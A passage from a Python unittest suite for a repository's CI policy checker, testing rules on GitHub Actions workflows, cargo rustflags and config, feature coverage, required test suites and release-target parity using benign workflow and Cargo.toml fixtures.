            ("job container env", _TC_OK.replace("    runs-on:", "    container:\n      image: rust:1\n      env:\n        RUSTFLAGS: --cfg x\n    runs-on:"), "runs in a `container:`"),
            ("job defaults working directory", _TC_OK.replace("    runs-on:", "    defaults:\n      run:\n        working-directory: x\n    runs-on:"), "working-directory"),
            ("workflow defaults working directory", _TC_OK.replace("on: [push]\n", "on: [push]\ndefaults:\n  run:\n    working-directory: x\n"), "working-directory"),
        ):
            with self.subTest(name):
                self.assertRefused(ci, needle)
        for name, config, needle in (
            ("config target cfg", '[target.wasm32-unknown-unknown]\nrustflags = ["--cfg", "x"]\n', "passes '--cfg'"),
            ("config target cfg string", '[target.wasm32-unknown-unknown]\nrustflags = "-C debuginfo=0 --cfg x"\n', "passes '--cfg'"),
            ("config build cfg", '[build]\nrustflags = ["--cfg=x"]\n', "[build] rustflags passes '--cfg=x'"),
            ("config cfg table target feature", "[target.'cfg(target_arch = \"wasm32\")']\nrustflags = [\"-Ctarget-feature=+simd128\"]\n", "passes `-C target-feature=+simd128`"),
            ("config codegen panic", '[target.wasm32-unknown-unknown]\nrustflags = ["--codegen", "panic=abort"]\n', "passes `-C panic=abort`"),
            ("config trailing codegen", '[build]\nrustflags = ["-C"]\n', "passes `-C `"),
            ("config rustflags not list", "[build]\nrustflags = 3\n", "is not a string or a list of strings"),
            ("config opt level", '[build]\nrustflags = ["-C", "opt-level=1"]\n', "passes `-C opt-level=1`"),
            ("config runner", '[target.wasm32-unknown-unknown]\nrunner = "x"\n', "sets ['runner']"),
            ("config linker", '[target.wasm32-unknown-unknown]\nlinker = "x"\n', "sets ['linker']"),
            ("config build rustc", '[build]\nrustc-wrapper = "x"\n', "[build] sets ['rustc-wrapper']"),
            ("config patch table", '[patch.crates-io]\np = { path = "x" }\n', "sets ['patch']"),
            ("config env table", '[env]\nX = "y"\n', "sets ['env']"),
            ("config unreadable", "[build\n", "`.cargo/config.toml` is unreadable"),
        ):
            with self.subTest(name):
                self.files[".cargo/config.toml"] = config
                self.assertRefused(_TC_OK, needle)
        del self.files[".cargo/config.toml"]
        with self.subTest("legacy config"):
            self.files[".cargo/config"] = "[build]\n"
            self.assertRefused(_TC_OK, "`.cargo/config` is a cargo config this check does not read")

    def test_claim_env_and_config_admitted(self) -> None:
        claim = _TC_CLAIM % _TC_RUN
        mold = _tc_ci(_TC_PIN + _tc_env(claim, 'RUSTFLAGS: ""')).replace("    runs-on:", "    env:\n      RUSTFLAGS: -C link-arg=-fuse-ld=mold\n    runs-on:")
        wf_env = _TC_OK.replace("on: [push]\n", 'on: [push]\nenv:\n  CARGO_TERM_COLOR: always\n  CARGO_INCREMENTAL: "0"\n')
        for name, ci in (
            ("empty rustflags", _tc_ci(_TC_PIN + _tc_env(claim, 'RUSTFLAGS: ""'))),
            ("job rustflags overridden by step", mold),
            ("chromedriver", _tc_ci(_TC_PIN + _tc_env(claim, "CHROMEDRIVER: chromedriver"))),
            ("inert key expression", _tc_ci(_TC_PIN + _tc_env(claim, "IPE_RUNTIME_DIR: ${{ github.workspace }}/x"))),
            ("inert geo port", _tc_ci(_TC_PIN + _tc_env(claim, 'IPE_GEO_CLIPBOARD_PORT: "0"'))),
            ("inert layout port", _tc_ci(_TC_PIN + _tc_env(claim, 'IPE_LAYOUT_FILL_PORT: "0"'))),
            ("inert focus port", _tc_ci(_TC_PIN + _tc_env(claim, 'IPE_FOCUS_ACROSS_PATCH_PORT: "0"'))),
            ("inert csp styles port", _tc_ci(_TC_PIN + _tc_env(claim, 'IPE_CSP_STYLES_PORT: "0"'))),
            ("literal option values", _tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN.replace("--features a", "--features=a,b:c/d+e@f.g-h_0"))),
            ("workflow term env", wf_env),
        ):
            with self.subTest(name):
                self.assertEqual(self.errors(ci), [])
        for name, config in (
            ("config debuginfo", '[target.wasm32-unknown-unknown]\nrustflags = ["-C", "debuginfo=0"]\n'),
            ("config joined codegen", '[build]\nrustflags = "-Cstrip=symbols --codegen=codegen-units=1"\n'),
            ("config other target cfg", '[target.wasm32-wasip1]\nrustflags = ["--cfg", "x"]\n'),
        ):
            with self.subTest(name):
                self.files[".cargo/config.toml"] = config
                self.assertEqual(self.errors(_TC_OK), [])

    def test_inert_claim_env_unread_by_build_scripts(self) -> None:
        inert = [k for k, v in verify_manifest._CLAIM_ENV.items() if v is None]
        self.assertTrue(inert)
        scripts = subprocess.run(
            ["git", "ls-files", "-z", "--", "build.rs", "*/build.rs"],
            cwd=os.path.dirname(verify_manifest.REPO_ROOT), capture_output=True, check=True,
        ).stdout.decode().split("\0")
        for rel in filter(None, scripts):
            with open(os.path.join(os.path.dirname(verify_manifest.REPO_ROOT), rel), encoding="utf-8") as f:
                text = f.read()
            for key in inert:
                with self.subTest(rel=rel, key=key):
                    self.assertNotIn(key, text)

    def test_job_level_continue_on_error_refused(self) -> None:
        ci = _TC_OK.replace("    runs-on:", "    continue-on-error: true\n    runs-on:")
        self.assertRefused(ci, "continue-on-error")

    def test_wrong_owner_job_refused(self) -> None:
        self.assertRefused(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN, job="other"), "the cell's owner is 'wasm'")

    def test_pin_mismatch_refused(self) -> None:
        self.assertRefused(_TC_OK.replace("wasm-bindgen@0.2.126", "wasm-bindgen@0.2.100"), "the Cargo.lock version")

    def test_lock_without_one_runner_version_refused(self) -> None:
        self.files["Cargo.lock"] = _lock(("p", None))
        self.assertRefused(_TC_OK, "must hold exactly one wasm-bindgen version")

    def test_cargo_install_runner_refused(self) -> None:
        ci = _TC_OK + "      - run: cargo install wasm-bindgen-cli --version 0.2.126\n"
        self.assertRefused(ci, "install the runner through the pinned")

    def test_claimless_wasm_test_refused(self) -> None:
        for line in (
            "cargo test -p p --target wasm32-unknown-unknown --lib",
            "cargo nextest run -p p --target wasm32-wasip1",
            "cargo test --target=wasm32-unknown-unknown -p p --features a --lib",
        ):
            with self.subTest(line=line):
                self.assertRefused(_TC_OK + f"      - run: {line}\n", "outside a claim step")

    def test_wasm_build_and_no_run_allowed(self) -> None:
        for line in (
            "cargo build -p p --target wasm32-unknown-unknown",
            "cargo test -p p --target wasm32-unknown-unknown --no-run",
        ):
            with self.subTest(line=line):
                self.assertEqual(self.errors(_TC_OK + f"      - run: {line}\n"), [])

    def test_unreadable_wasm_cargo_refused(self) -> None:
        self.assertRefused(_TC_OK + "      - run: cargo test --target wasm32-unknown-unknown --bogus\n", "cannot read")

    def test_owner_not_required_refused(self) -> None:
        self.files[".github/ci/required-set.json"] = json.dumps([{"context": "other", "integration_id": 15368}])
        self.assertRefused(_TC_OK, "blocks nothing")

    def test_owner_advisory_refused(self) -> None:
        self.files[".github/ci/check-manifest.yml"] = _TC_MANIFEST.replace("gate", "advisory")
        self.assertRefused(_TC_OK, "blocks nothing")

    def test_owner_nightly_gate_passes(self) -> None:
        self.files[".github/ci/check-manifest.yml"] = _TC_MANIFEST.replace("gate", "nightly-gate")
        self.files[".github/ci/required-set.json"] = json.dumps([{"context": "other", "integration_id": 15368}])
        self.assertEqual(self.errors(_TC_OK), [])

    def test_owner_without_manifest_entry_refused(self) -> None:
        self.assertRefused(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN, name="renamed"), "has no manifest entry produced by ci.yml")

    def test_owner_aggregated_by_required_gate_passes(self) -> None:
        self.files[".github/ci/check-manifest.yml"] = _TC_MANIFEST + "    aggregates:\n      - wasm\n"
        self.assertEqual(self.errors(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN, name="leg")), [])

    def test_owner_aggregated_by_unrequired_gate_refused(self) -> None:
        self.files[".github/ci/check-manifest.yml"] = _TC_MANIFEST + "    aggregates:\n      - wasm\n"
        self.files[".github/ci/required-set.json"] = json.dumps([{"context": "other", "integration_id": 15368}])
        self.assertRefused(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN, name="leg"), "blocks nothing")

    def test_owner_aggregated_by_advisory_refused(self) -> None:
        manifest = _TC_MANIFEST.replace("gate", "advisory") + "    aggregates:\n      - wasm\n"
        self.files[".github/ci/check-manifest.yml"] = manifest
        self.assertRefused(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN, name="leg"), "blocks nothing")

    def test_informational_owner_aggregated_by_required_gate_passes(self) -> None:
        own = "  - context: leg\n    disposition: informational\n    producer: ci.yml\n"
        self.files[".github/ci/check-manifest.yml"] = _TC_MANIFEST + "    aggregates:\n      - wasm\n" + own
        self.assertEqual(self.errors(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN, name="leg")), [])

    def test_informational_owner_aggregated_by_unrequired_gate_refused(self) -> None:
        own = "  - context: leg\n    disposition: informational\n    producer: ci.yml\n"
        self.files[".github/ci/check-manifest.yml"] = _TC_MANIFEST + "    aggregates:\n      - wasm\n" + own
        self.files[".github/ci/required-set.json"] = json.dumps([{"context": "other", "integration_id": 15368}])
        self.assertRefused(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN, name="leg"), "blocks nothing")

    def test_informational_owner_unaggregated_refused(self) -> None:
        own = "  - context: leg\n    disposition: informational\n    producer: ci.yml\n"
        self.files[".github/ci/check-manifest.yml"] = _TC_MANIFEST + own
        self.assertRefused(_tc_ci(_TC_PIN + _TC_CLAIM % _TC_RUN, name="leg"), "blocks nothing")

    def test_bad_claims_table_refused(self) -> None:
        self.files[".github/ci/test-claims.yml"] = "cells: []\n"
        self.assertRefused(_TC_OK, "non-empty `cells`")


_SUITE_WF = """\
name: w
on:
  pull_request:
jobs:
  guard:
JOB_KEYS    runs-on: ubuntu-latest
    steps:
      - run: echo hi
      - name: suite
STEP_KEYS        run: RUN
"""

_SUITE_GATE = [{"context": "guard", "disposition": "gate", "producer": "w.yml"}]


class TestCiSuitesRequired(unittest.TestCase):
    """Check 21: every `.github/ci/test_*.py` runs in an unconditional required job."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name
        _write(os.path.join(self.root, "ci", "test_a.py"), "")

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(
        self,
        run: str = "python3 .github/ci/test_a.py -v",
        job_keys: str = "",
        step_keys: str = "",
        entries: list[dict] | None = None,
    ) -> list[str]:
        wf = _SUITE_WF.replace("JOB_KEYS", job_keys).replace("STEP_KEYS", step_keys).replace("RUN", run)
        _write(os.path.join(self.root, "workflows", "w.yml"), wf)
        errors: list[str] = []
        check_ci_suites_required(_load(self.root, errors), _SUITE_GATE if entries is None else entries, errors)
        return errors

    def assertRefused(self, errors: list[str]) -> None:
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("test_a.py is run by no required job", errors[0])

    def test_suite_in_unconditional_gate_job_passes(self) -> None:
        self.assertEqual(self.errors(), [])
        self.assertEqual(self.errors(run="python3 .github/ci/test_a.py"), [])

    def test_suite_run_by_no_job_refused(self) -> None:
        self.assertRefused(self.errors(run="python3 .github/ci/other.py -v"))

    def test_suite_in_non_gate_job_refused(self) -> None:
        self.assertRefused(self.errors(entries=[{**_SUITE_GATE[0], "disposition": "informational"}]))

    def test_suite_in_other_producers_job_refused(self) -> None:
        self.assertRefused(self.errors(entries=[{**_SUITE_GATE[0], "producer": "ci.yml"}]))

    def test_conditional_job_refused(self) -> None:
        self.assertRefused(self.errors(job_keys="    if: github.event_name == 'push'\n"))
        self.assertRefused(self.errors(job_keys="    continue-on-error: true\n"))

    def test_masked_or_skippable_step_refused(self) -> None:
        self.assertRefused(self.errors(step_keys="        if: false\n"))
        self.assertRefused(self.errors(step_keys="        continue-on-error: true\n"))
        self.assertRefused(self.errors(step_keys="        working-directory: sub\n"))

    def test_run_not_exactly_the_suite_refused(self) -> None:
        self.assertRefused(self.errors(run="python3 .github/ci/test_a.py -v || true"))
        self.assertRefused(self.errors(run="python3 .github/ci/test_a.py -k one"))
        self.assertRefused(self.errors(run="python3 .github/ci/test_a.pyx"))

    def test_live_tree_runs_every_suite(self) -> None:
        errors: list[str] = []
        check_ci_suites_required(_load(verify_manifest.REPO_ROOT, errors), verify_manifest.load_manifest()["checks"], errors)
        self.assertEqual(errors, [])

_FC_CI = """\
on: pull_request
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: cargo nextest run -p ipe
  wasi-run:
    runs-on: ubuntu-latest
    steps:
      - run: cargo clippy -p ipe --features wasi_run,signing --all-targets
  advisory:
    runs-on: ubuntu-latest
    steps:
      - run: cargo check -p ipe --all-features
"""
_FC_ENTRIES = [{"context": "test", "disposition": "gate", "producer": "ci.yml", "aggregates": ["wasi-run"]}]
_FC_FILES = {
    "Cargo.toml": '[workspace]\nmembers = ["src/ipe-cli", "src/compiler/ffi", "src/runtime/rust"]\n',
    "src/ipe-cli/Cargo.toml": (
        '[package]\nname = "ipe"\n'
        "[features]\nsigning = []\nwasi_run = []\n"
        '[dev-dependencies]\nipe_ffi = { path = "../compiler/ffi", features = ["testing"] }\n'
    ),
    "src/compiler/ffi/Cargo.toml": '[package]\nname = "ipe_ffi"\n[features]\ntesting = []\n',
    "src/runtime/rust/Cargo.toml": '[package]\nname = "ipe-runtime-rust"\n[features]\nasync = []\n',
}


class TestFeatureCoverage(unittest.TestCase):
    """Check 22: every cargo feature is compiled by a required ci.yml job."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.repo = self._tmp.name
        self.root = os.path.join(self.repo, ".github")
        self.files = dict(_FC_FILES)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, ci: str = _FC_CI, entries: list[dict] | None = None) -> list[str]:
        for rel, text in self.files.items():
            _write(os.path.join(self.repo, rel), text)
        _write(os.path.join(self.root, "workflows", "ci.yml"), ci)
        errors: list[str] = []
        check_feature_coverage(_load(self.root, errors), _FC_ENTRIES if entries is None else entries, errors, tracked=sorted(self.files))
        return errors

    def assertRefused(self, ci: str, needle: str) -> None:
        errors = self.errors(ci)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def with_wasi_run(self, run: str) -> str:
        return _FC_CI.replace("cargo clippy -p ipe --features wasi_run,signing --all-targets", run)

    def test_valid_workspace_passes(self) -> None:
        self.assertEqual(self.errors(), [])

    def test_repo_passes(self) -> None:
        errors: list[str] = []
        check_feature_coverage(_load(verify_manifest.REPO_ROOT, errors), verify_manifest.load_manifest()["checks"], errors)
        self.assertEqual(errors, [])

    def test_uncovered_feature_refused(self) -> None:
        self.assertRefused(self.with_wasi_run("cargo clippy -p ipe --features wasi_run --all-targets"), "'signing'")

    def test_misspelled_feature_value_refused(self) -> None:
        self.assertRefused(
            self.with_wasi_run("cargo clippy -p ipe --features wasi_run,sign1ng --all-targets"), "'signing'"
        )

    def test_every_feature_flag_spelling_covers(self) -> None:
        for run in (
            "cargo clippy -p ipe -F wasi_run,signing --all-targets",
            "cargo clippy -p ipe --features=wasi_run --features signing --all-targets",
            "cargo clippy -p ipe --features ipe/wasi_run,ipe/signing --all-targets",
            "cargo clippy -p ipe --all-features --all-targets",
        ):
            with self.subTest(run=run):
                self.assertEqual(self.errors(self.with_wasi_run(run)), [])

    def test_a_feature_another_feature_lists_is_covered_through_it(self) -> None:
        self.files["src/ipe-cli/Cargo.toml"] = self.files["src/ipe-cli/Cargo.toml"].replace(
            "wasi_run = []\n", 'wasi_run = []\nfull = ["signing", "wasi_run"]\n'
        )
        self.assertRefused(_FC_CI, "'full'")
        self.assertEqual(self.errors(self.with_wasi_run("cargo clippy -p ipe --features full --all-targets")), [])

    def test_all_features_covers_only_the_selected_members(self) -> None:
        self.assertRefused(self.with_wasi_run("cargo clippy -p ipe_ffi --all-features"), "'signing'")

    def test_dev_dependency_edge_covers_when_tests_compile(self) -> None:
        self.assertEqual(self.errors(), [])
        errors = self.errors(
            self.with_wasi_run("cargo clippy -p ipe --features wasi_run,signing").replace(
                "cargo nextest run -p ipe", "cargo check -p ipe"
            )
        )
        self.assertTrue(any("'testing'" in e for e in errors), errors)

    def test_normal_dependency_edge_covers(self) -> None:
        self.files["src/ipe-cli/Cargo.toml"] = self.files["src/ipe-cli/Cargo.toml"].replace(
            "[dev-dependencies]", "[dependencies]"
        )
        ci = self.with_wasi_run("cargo check -p ipe --features wasi_run,signing").replace(
            "cargo nextest run -p ipe", "cargo check -p ipe"
        )
        self.assertEqual(self.errors(ci), [])

    def test_optional_dependency_edge_covers_nothing(self) -> None:
        self.files["src/ipe-cli/Cargo.toml"] = self.files["src/ipe-cli/Cargo.toml"].replace(
            "[dev-dependencies]\nipe_ffi = {", "[dependencies]\nipe_ffi = { optional = true,"
        )
        ci = self.with_wasi_run("cargo check -p ipe --features wasi_run,signing").replace(
            "cargo nextest run -p ipe", "cargo check -p ipe"
        )
        self.assertRefused(ci, "'testing'")

    def test_feature_in_a_non_required_job_refused(self) -> None:
        ci = self.with_wasi_run("cargo clippy -p ipe --all-targets")
        self.assertRefused(ci, "'wasi_run'")
        self.assertRefused(ci, "'signing'")

    def test_masked_job_or_step_covers_nothing(self) -> None:
        masked_job = _FC_CI.replace("  wasi-run:\n", "  wasi-run:\n    continue-on-error: true\n")
        self.assertRefused(masked_job, "'signing'")
        masked_step = _FC_CI.replace(
            "      - run: cargo clippy -p ipe --features", "      - if: false\n        run: cargo clippy -p ipe --features"
        )
        self.assertRefused(masked_step, "'signing'")
        dead_job = _FC_CI.replace("  wasi-run:\n", "  wasi-run:\n    if: false\n")
        self.assertRefused(dead_job, "'signing'")

    def test_conditional_step_covers_nothing(self) -> None:
        conditional = _FC_CI.replace(
            "      - run: cargo clippy -p ipe --features",
            "      - if: github.event_name == 'workflow_dispatch'\n        run: cargo clippy -p ipe --features",
        )
        errors = self.errors(conditional)
        self.assertTrue(
            any("feature 'signing'" in e and "enabled by no command" in e for e in errors), errors
        )

    def test_conditional_step_inside_a_local_action_covers_nothing(self) -> None:
        action = (
            "runs:\n  using: composite\n  steps:\n"
            "    - IF\n      shell: bash\n      run: cargo clippy -p ipe --features wasi_run,signing\n"
        )
        ci = _FC_CI.replace(
            "      - run: cargo clippy -p ipe --features wasi_run,signing --all-targets",
            "      - uses: ./.github/actions/feat",
        )
        self.files[".github/actions/feat/action.yml"] = action.replace("IF\n      ", "")
        self.assertEqual(self.errors(ci), [])
        self.files[".github/actions/feat/action.yml"] = action.replace("IF", "if: inputs.full == 'true'")
        self.assertRefused(ci, "'signing'")

    def test_weak_dependency_feature_covers_nothing(self) -> None:
        self.files["src/ipe-cli/Cargo.toml"] = self.files["src/ipe-cli/Cargo.toml"].replace(
            "signing = []\n", 'signing = ["ipe_ffi?/extra"]\n'
        )
        self.files["src/compiler/ffi/Cargo.toml"] += "extra = []\n"
        self.assertRefused(_FC_CI, "'extra'")
        self.files["src/ipe-cli/Cargo.toml"] = self.files["src/ipe-cli/Cargo.toml"].replace(
            "ipe_ffi?/extra", "ipe_ffi/extra"
        )
        self.assertEqual(self.errors(), [])

    def test_workspace_exclude_is_not_counted(self) -> None:
        self.assertRefused(
            self.with_wasi_run("cargo clippy --workspace --exclude ipe-runtime-rust --all-features"), "'signing'"
        )

    def test_unreadable_feature_command_refused(self) -> None:
        self.assertRefused(
            self.with_wasi_run("cargo xtask-alias -p ipe --features wasi_run,signing"), "cannot be read"
        )

    def test_unreadable_command_without_features_is_not_a_feature_claim(self) -> None:
        ci = _FC_CI.replace("      - run: cargo nextest run -p ipe\n", "      - run: cargo xtask-alias\n      - run: cargo nextest run -p ipe\n")
        self.assertEqual(self.errors(ci), [])

    def test_exemption_is_exactly_the_runtime_crate(self) -> None:
        self.assertEqual(sorted(verify_manifest.FEATURE_COVERAGE_EXEMPT), ["src/runtime/rust"])
        with mock.patch.object(verify_manifest, "FEATURE_COVERAGE_EXEMPT", {}):
            self.assertRefused(_FC_CI, "'async'")

    def test_stale_exemption_refused(self) -> None:
        with mock.patch.object(
            verify_manifest, "FEATURE_COVERAGE_EXEMPT", {"src/runtime/rust": "x", "src/nowhere": "x"}
        ):
            self.assertRefused(_FC_CI, "names 'src/nowhere'")
        self.files["src/runtime/rust/Cargo.toml"] = '[package]\nname = "ipe-runtime-rust"\n'
        self.assertRefused(_FC_CI, "names 'src/runtime/rust'")

_RT_CI = """\
on: pull_request
env:
  CARGO_TERM_COLOR: always
  CARGO_INCREMENTAL: '0'
jobs:
  release-targets-run:
    strategy:
      fail-fast: false
      matrix:
        include:
          - os: ubuntu-latest
            target: x86_64-unknown-linux-musl
    runs-on: ${{ matrix.os }}
    steps:
      - uses: actions/checkout@0000000000000000000000000000000000000000
      - uses: ./.github/actions/release-target-toolchain
        with:
          target: ${{ matrix.target }}
      - name: Check ipe + ipe-ffi-inspector
        shell: bash
        env:
          TARGET: ${{ matrix.target }}
        run: cargo check --release --locked --features wasi_run --target "$TARGET" -p ipe -p ipe-ffi-inspector
"""
_RT_MANUAL = """\
on: workflow_dispatch
jobs:
  release-targets-native:
    strategy:
      fail-fast: false
      matrix:
        include:
          - os: macos-latest
            target: aarch64-apple-darwin
    runs-on: ${{ matrix.os }}
    steps:
      - uses: actions/checkout@0000000000000000000000000000000000000000
      - uses: ./.github/actions/release-target-toolchain
        with:
          target: ${{ matrix.target }}
      - name: Check ipe + ipe-ffi-inspector
        shell: bash
        env:
          TARGET: ${{ matrix.target }}
        run: cargo check --release --locked --features wasi_run --target "$TARGET" -p ipe -p ipe-ffi-inspector
  release-targets-freebsd:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@0000000000000000000000000000000000000000
      - uses: vmactions/freebsd-vm@0000000000000000000000000000000000000000
        with:
          disable-cache: "true"
          prepare: pkg install -y rust
          run: |
            cargo check --release --locked --features wasi_run -p ipe -p ipe-ffi-inspector
"""
_RT_RELEASE = """\
on: workflow_dispatch
jobs:
  resolve-tag:
    runs-on: ubuntu-latest
    steps:
      - run: echo "tag=v1.0.0" >> "$GITHUB_OUTPUT"
  build:
    needs: resolve-tag
    strategy:
      fail-fast: false
      matrix:
        include:
          - os: ubuntu-latest
            artifact: ipe-linux-x64
            target: x86_64-unknown-linux-musl
            ext: ''
          - os: macos-latest
            artifact: ipe-darwin-arm64
            target: aarch64-apple-darwin
            ext: ''
    runs-on: ${{ matrix.os }}
    steps:
      - uses: actions/checkout@0000000000000000000000000000000000000000
        with:
          ref: ${{ needs.resolve-tag.outputs.tag }}
      - uses: ./.github/actions/release-target-toolchain
        with:
          target: ${{ matrix.target }}
      - name: Build ipe + ipe-ffi-inspector
        shell: bash
        env:
          TARGET: ${{ matrix.target }}
        run: cargo build --release --locked --features wasi_run --target "$TARGET" -p ipe -p ipe-ffi-inspector
      - name: Stage
        shell: bash
        env:
          TARGET: ${{ matrix.target }}
          EXT: ${{ matrix.ext }}
        run: |
          mkdir -p dist
          cp "target/$TARGET/release/ipe$EXT" dist/
  build-freebsd:
    needs: resolve-tag
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@0000000000000000000000000000000000000000
        with:
          ref: ${{ needs.resolve-tag.outputs.tag }}
      - uses: vmactions/freebsd-vm@0000000000000000000000000000000000000000
        with:
          disable-cache: "true"
          prepare: pkg install -y rust
          run: |
            cargo build --release --locked --features wasi_run -p ipe -p ipe-ffi-inspector
            mkdir -p dist
            cp target/release/ipe dist/ipe
      - uses: actions/upload-artifact@0000000000000000000000000000000000000000
        with:
          name: ipe-freebsd-x64
          path: dist/ipe-freebsd-x64.tar.gz
  release:
    needs: [build, build-freebsd]
    runs-on: ubuntu-latest
    steps:
      - run: |
          expected="ipe-linux-x64 ipe-darwin-arm64 ipe-freebsd-x64"
          echo done
"""
# The local actions the native jobs run, as the repository holds them:
# check 23 pins their bodies, so the fixture is the real text.
_RT_REPO = os.path.dirname(os.path.dirname(HERE))


def _rt_action_text(name: str) -> str:
    with open(os.path.join(_RT_REPO, ".github", "actions", name, "action.yml")) as f:
        return f.read()


_RT_ACTION = _rt_action_text("rust-toolchain-pinned")
_RT_TOOLCHAIN = _rt_action_text("release-target-toolchain")
_RT_APT = _rt_action_text("apt-install")
# The first line of `_RT_APT`'s one `run` text, where a test splices a line.
_RT_APT_RUN = "      run: |\n        set -euo pipefail\n"


class TestReleaseTargetParity(unittest.TestCase):
    """Check 23: ci.yml checks exactly the targets release.yml builds, each
    job an allowlist: its one checkout, the shared toolchain step, its one
    pinned cargo line, nothing between them."""

    def errors(
        self,
        ci: str = _RT_CI,
        release: str = _RT_RELEASE,
        action: str | None = _RT_ACTION,
        toolchain: str | None = _RT_TOOLCHAIN,
        apt: str | None = _RT_APT,
        manual: str | None = _RT_MANUAL,
    ) -> list[str]:
        with tempfile.TemporaryDirectory() as repo:
            root = os.path.join(repo, ".github")
            _write(os.path.join(root, "workflows", "ci.yml"), ci)
            if manual is not None:
                _write(os.path.join(root, "workflows", "release-targets.yml"), manual)
            _write(os.path.join(root, "workflows", "release.yml"), release)
            if action is not None:
                _write(os.path.join(root, "actions", "rust-toolchain-pinned", "action.yml"), action)
            if toolchain is not None:
                _write(os.path.join(root, "actions", "release-target-toolchain", "action.yml"), toolchain)
            if apt is not None:
                _write(os.path.join(root, "actions", "apt-install", "action.yml"), apt)
            errors: list[str] = []
            check_release_target_parity(_load(root, errors), errors)
            return errors

    def assertRefused(
        self,
        needle: str,
        ci: str = _RT_CI,
        release: str = _RT_RELEASE,
        action: str | None = _RT_ACTION,
        toolchain: str | None = _RT_TOOLCHAIN,
        apt: str | None = _RT_APT,
        manual: str | None = _RT_MANUAL,
    ) -> None:
        errors = self.errors(ci, release, action, toolchain, apt, manual)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    @staticmethod
    def swap(text: str, old: str, new: str) -> str:
        assert text.count(old) >= 1, old
        return text.replace(old, new)

    _APT_PINNED = "apt-install' step 1.run is"

    def apt_first(self, line: str) -> str:
        """`_RT_APT` with `line` (its continuation lines at the run's
        indentation) run before its first line."""
        return self.swap(_RT_APT, _RT_APT_RUN, "      run: |\n        " + line.replace("\n", "\n        ") + "\n        set -euo pipefail\n")

    _CI_CARGO = "      - name: Check ipe + ipe-ffi-inspector\n"
    _REL_CARGO = "      - name: Build ipe + ipe-ffi-inspector\n"
    _CI_VM_RUN = "          run: |\n            cargo check"
    _REL_VM_RUN = "          run: |\n            cargo build"
    _CI_CARGO_RUN = "        run: cargo check --release"
    _REL_CARGO_RUN = "        run: cargo build --release"
    _MUSL_IF = "contains(inputs.target, 'musl')"
    _NATIVE_3 = ("ci.yml job 'release-targets-run' step 3", "release.yml job 'build' step 3")

    def before_cargo(self, step: str) -> tuple[str, str]:
        """`step` run between the shared toolchain step and the cargo step."""
        return (
            self.swap(_RT_CI, self._CI_CARGO, step + self._CI_CARGO),
            self.swap(_RT_RELEASE, self._REL_CARGO, step + self._REL_CARGO),
        )

    def assertRefusedBeforeCargo(self, line: str) -> None:
        """`line` is refused wherever it can run before a cargo command: as a
        step between the shared step and the cargo step (on either side alone),
        as a line of the cargo step, as a VM line before the cargo line, and as
        a step of the shared action."""
        def at(n: int) -> str:
            return line.replace("\n", "\n" + " " * n)

        step = f"      - shell: bash\n        run: |\n          {at(10)}\n"
        ci, release = self.before_cargo(step)
        for needle in self._NATIVE_3:
            self.assertRefused(needle, ci, release)
        self.assertRefused("ci.yml job 'release-targets-run' step 3", ci)
        self.assertRefused("release.yml job 'build' step 3", release=release)
        self.assertRefused("ci.yml job 'release-targets-run' has 4 steps", ci)
        ci = self.swap(_RT_CI, self._CI_CARGO_RUN, f"        run: |\n          {at(10)}\n          cargo check --release")
        release = self.swap(_RT_RELEASE, self._REL_CARGO_RUN, f"        run: |\n          {at(10)}\n          cargo build --release")
        self.assertRefused("ci.yml job 'release-targets-run' step 3.run is", ci)
        self.assertRefused("release.yml job 'build' step 3.run is", release=release)
        manual = self.swap(_RT_MANUAL, self._CI_VM_RUN, f"          run: |\n            {at(12)}\n            cargo check")
        release = self.swap(_RT_RELEASE, self._REL_VM_RUN, f"          run: |\n            {at(12)}\n            cargo build")
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' step 2.with.run is", manual=manual)
        self.assertRefused("release.yml job 'build-freebsd' step 2.with.run is", release=release)
        toolchain = self.swap(
            _RT_TOOLCHAIN, "    - name: Install musl toolchain (linux)\n", f"    - shell: bash\n      run: |\n        {at(8)}\n    - name: Install musl toolchain (linux)\n"
        )
        self.assertRefused("release-target-toolchain' has 3 steps where its pin has 2", toolchain=toolchain)

    def test_matching_workflows_pass(self) -> None:
        self.assertEqual(self.errors(), [])

    def test_repo_workflows_pass(self) -> None:
        errors: list[str] = []
        check_release_target_parity(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_target_checked_nowhere_refused(self) -> None:
        unchecked = "but neither ci.yml's release-targets-run nor release-targets.yml's release-targets-native checks it"
        manual = self.swap(_RT_MANUAL, "target: aarch64-apple-darwin", "target: x86_64-apple-darwin")
        self.assertRefused("'aarch64-apple-darwin' " + unchecked, manual=manual)
        ci = self.swap(_RT_CI, "target: x86_64-unknown-linux-musl", "target: aarch64-unknown-linux-musl")
        self.assertRefused("'x86_64-unknown-linux-musl' " + unchecked, ci)

    def test_linux_leg_outside_the_merge_queue_refused(self) -> None:
        linux = "          - os: ubuntu-latest\n            target: x86_64-unknown-linux-musl\n"
        mac = "          - os: macos-latest\n            target: aarch64-apple-darwin\n"
        ci = self.swap(_RT_CI, linux, mac)
        manual = self.swap(_RT_MANUAL, mac, linux)
        self.assertRefused(
            "release-targets.yml checks 'x86_64-unknown-linux-musl' on 'ubuntu-latest', a Linux runner", ci, manual=manual
        )
        self.assertEqual(
            [e for e in self.errors(ci, manual=manual) if "Linux runner" not in e], []
        )

    def test_target_checked_twice_refused(self) -> None:
        leg = "          - os: macos-latest\n            target: aarch64-apple-darwin\n"
